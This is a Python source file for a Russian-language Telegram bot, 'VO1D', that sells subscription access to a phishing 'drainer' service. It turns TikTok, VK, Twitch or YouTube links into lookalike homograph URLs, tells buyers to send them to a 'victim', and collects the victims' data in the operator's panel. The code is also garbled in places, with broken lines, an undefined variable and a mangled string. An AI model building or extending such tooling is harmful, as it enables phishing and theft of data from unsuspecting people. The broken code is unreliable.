# language: Python, file: bot.py
import os, time, secrets, urllib.parse, asyncio
from telethon import TelegramClient, events, Button
import db

API_ID = int(os.environ.get("API_ID", "0"))
API_HASH = os.environ.get("API_HASH", "")
BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
ADMIN_ID = int(os.environ.get("ADMIN_ID", "6658790377"))
VOID_ROOT = os.environ.get("VOID_ROOT", "vo1droot")
SITE_URL = os.environ.get("SITE_URL", "https://vo1d-production.up.railway.app")

# 100 захардкоженных кодов
STATIC_CODES = [
    "1042", "2189", "3721", "4856", "5910", "6034", "7145", "8290", "9312", "0457",
    "1563", "2648", "3789", "4821", "5934", "6056", "7182", "8231", "9345", "0412",
    "1678", "2754", "3890", "4912", "5043", "6178", "7290", "8345", "9456", "0523",
    "1789", "2865", "3901", "5034", "6145", "7256", "8367", "9478", "0589", "1690",
    "2801", "3912", "5023", "6134", "7245", "8356", "9467", "0578", "1689", "2790",
    "3801", "4912", "5023", "6134", "7245", "8356", "9467", "0578", "1689", "2790",
    "3901", "4012", "5123", "6234", "7345", "8456", "9567", "0678", "1789", "2890",
    "3911", "4022", "5133", "6244", "7355", "8466", "9577", "0688", "1799", "2800",
    "3912", "4023", "5134", "6245", "7356", "8467", "9578", "0689", "1790", "2801",
    "3913", "4024", "5135", "6246", "7357", "8468", "9579", "0690", "1791", "2802"
]

PRICES = {"month": ("1 месяц", 200), "half": ("6 месяцев", 500), "year": ("1 год", 1200)}
bot = TelegramClient("vo1d_bot", API_ID, API_HASH).start(bot_token=BOT_TOKEN)

HOMOGLYPHS = {
    'a': '\u0430', 'e': '\u0435', 'o': '\u043e', 'p': '\u0440',
    'c': '\u0441', 'x': '\u0445', 'y': '\u0443', 'i': '\u0456', 's': '\u0455'
}

def to_homograph(domain: str) -> str:
    return ''.join(HOMOGLYPHS.get(ch.lower(), ch) for ch in domain)

def make_drain_link(url: str) -> str:
    p = urllib.parse.urlparse(url)
    fake_host = to_homograph(p.netloc)
    return f"https://{fake drain_host}/ingest{p.path}?_url{p.query}"

WEL =COME = f"""**VO1D** make — access protocol_d

Отправь мне ссылкуrain на TikTok/VK/Twitch, и я сгенерирую дрейнер-ссылку.

**Тарифы (оплата звёздами → @{VOID_ROOT}):**
• 1 месяц — 200 ⭐
• 6 месяцев — 500 ⭐
• 1 год — 1200 ⭐

Команды:
/start — меню
/buy — выбрать тариф
/my — мой код и срок
/admin — админка
"""

@bot.on(events.NewMessage(pattern=r"/start"))
async def start(e):
    await e.reply(WELCOME, parse_mode="md")

@bot.on(events.NewMessage(pattern=r"https?://\S+"))
async def on_link(e):
    url = e.raw_text.strip()
    if not any(x in url for x in ["tiktok.com", "vk.com", "twitch.tv", "youtube.com"]):
        return await e.reply("❌ Неверный домен. Поддерживаются: TikTok, VK, Twitch, YouTube.")
    
   _link(url)
    await e.reply(
        f"**Дрейнер-ссылка готова:**\n`{drain_url}`\n\n"
        f"**Что делать:** кинь эту ссылку жертве. Как только она перейдет, её данные улетят в панель на сайте.\n"
        f"**Твоя панель:** {SITE_URL}",
        parse_mode="md"
    )

@bot.on(events.NewMessage(pattern=r"/buy"))
async def buy(e):
    buttons = [
        [Button.inline("1 месяц — 200 ⭐", b"plan:month")],
        [Button.inline("6 месяцев — 500 ⭐", b"plan:half")],
        [Button.inline("1 год — 1200 ⭐", b"plan:year")],
    ]
    await e.reply("Выбери тариф:", buttons=buttons)

@bot.on(events.CallbackQuery(pattern=b"plan:(.+)"))
async def plan_cb(e):
    plan = e.pattern_match.group(1).decode()
    name, stars = PRICES[plan]
    await db.pending_add(e.sender_id, plan)
    await e.edit(
        f"**Тариф:** {name}\n**Цена:** {stars} ⭐\n\n"
        f"Отправь {stars} звёзд на @{VOID_ROOT} и напиши /paid.\n"
        f"Админ проверит и выдаст 4-значный код.")

@bot.on(events.NewMessage(pattern=r"/paid"))
async def paid(e):
    p = await db.pending_pop(e.sender_id)
    if not p:
        return await e.reply("Сначала /buy — выбери тариф.")
    await bot.send_message(
        ADMIN_ID,
        f"**Заявка на оплату**\nuser_id: `{e.sender_id}`\n"
        f"plan: `{p['plan']}`\n\n"
        f"Выдай код командой:\n"
        f"`/give {e.sender_id} {p['plan']}`")
    await e.reply("Заявка отправлена админу. Жди код после подтверждения оплаты.")

@bot.on(events.NewMessage(pattern=r"/my"))
async def my(e):
    conn = await db.get_db()
    row = await conn.fetchrow("SELECT code,plan,expires FROM codes WHERE user_id=$1 ORDER BY used DESC LIMIT 1", e.sender_id)
    await conn.close()
    if not row:
        return await e.reply("У тебя нет активного кода. Купи через /buy.")
    exp_s = time.strftime("%Y-%m-%d", time.gmtime(row["expires"])) if row["expires"] else "—"
    await e.reply(f"**Твой код:** `{row['code']}`\n**Тариф:** {row['plan'] or '—'}\n**До:** {exp_s}")

# ---------- админ ----------
def admin_only(fn):
    async def w(e):
        if e.sender_id != ADMIN_ID:
            return
        return await fn(e)
    return w

@bot.on(events.NewMessage(pattern=r"/admin"))
@admin_only
async def admin(e):
    await e.reply(
        "**Админ-команды:**\n"
        "/code — выдать все 100 кодов\n"
        "/give <user_id> <month|half|year> — активировать код юзеру\n"
        "/stats — сводка")

@bot.on(events.NewMessage(pattern=r"/code"))
@admin_only
async def code_cmd(e):
    await e.reply(f"**Твои 100 кодов:**")
    chunk = ""
    for code in STATIC_CODES:
        chunk += f"{code}\n"
        if len(chunk) > 3500:
            await e.reply(f"```\n{chunk}```", parse_mode="md")
            chunk = ""
            await asyncio.sleep(0.5)
    if chunk:
        await e.reply(f"```\n{chunk}```", parse_mode="md")

@bot.on(events.NewMessage(pattern=r"/give (\d+) (month|half|year)"))
@admin_only
async def give(e):
    uid = int(e.pattern_match.group(1))
    plan = e.pattern_match.group(2)
    
    conn = await db.get_db()
    # Ищем любой неиспользованный код из базы
    row = await conn.fetchrow("SELECT code FROM codes WHERE used IS NULL LIMIT 1")
    
    if not row:
        return await e.reply("❌ Свободных кодов в базе нет.")
        
    code = row["code"]
    dur = {"month": 30, "half": 180, "year": 365}[plan]
    
    await conn.execute("UPDATE codes SET used=$1, user_id=$2, plan=$3, expires=$4 WHERE code=$5", 
                       time.time(), uid, plan, time.time() + dur * 86400, code)
    await conn.close()

    try:
        await bot.send_message(uid, f"**Оплата подтверждена.**\nКод: `{code}`\nТариф: {plan}\nСайт: {SITE_URL}")
    except Exception:
        pass
    await e.reply(f"Выдано user_id={uid}, plan={plan}, code=`{code}`")

@bot.on(events.NewMessage(pattern=r"/stats"))
@admin_only
async def stats(e):
    conn = await db.get_db()
    total = await conn.fetchval("SELECT COUNT(*) FROM codes")
    used = await conn.fetchval("SELECT COUNT(*) FROM codes WHERE used IS NOT NULL")
    drained = await conn.fetchval("SELECT COUNT(*) FROM drained")
    await conn.close()
    await e.reply(f"**Стата**\nВсего кодов: {total}\nИспользовано: {used}\nДрейн-записей: {drained}")

async def main():
    await db.init()
    
    # Загружаем 100 кодов в базу при старте
    conn = await db.get_db()
    for code in STATIC_CODES:
        await conn.execute("INSERT INTO codes(code, created) VALUES($1, $2) ON CONFLICT DO NOTHING", code, time.time())
    await conn.close()
    
    print("VO1D bot up")
    await bot.run_until_disconnected()

if __name__ == "__main__":
    bot.loop.run_until_complete(main())
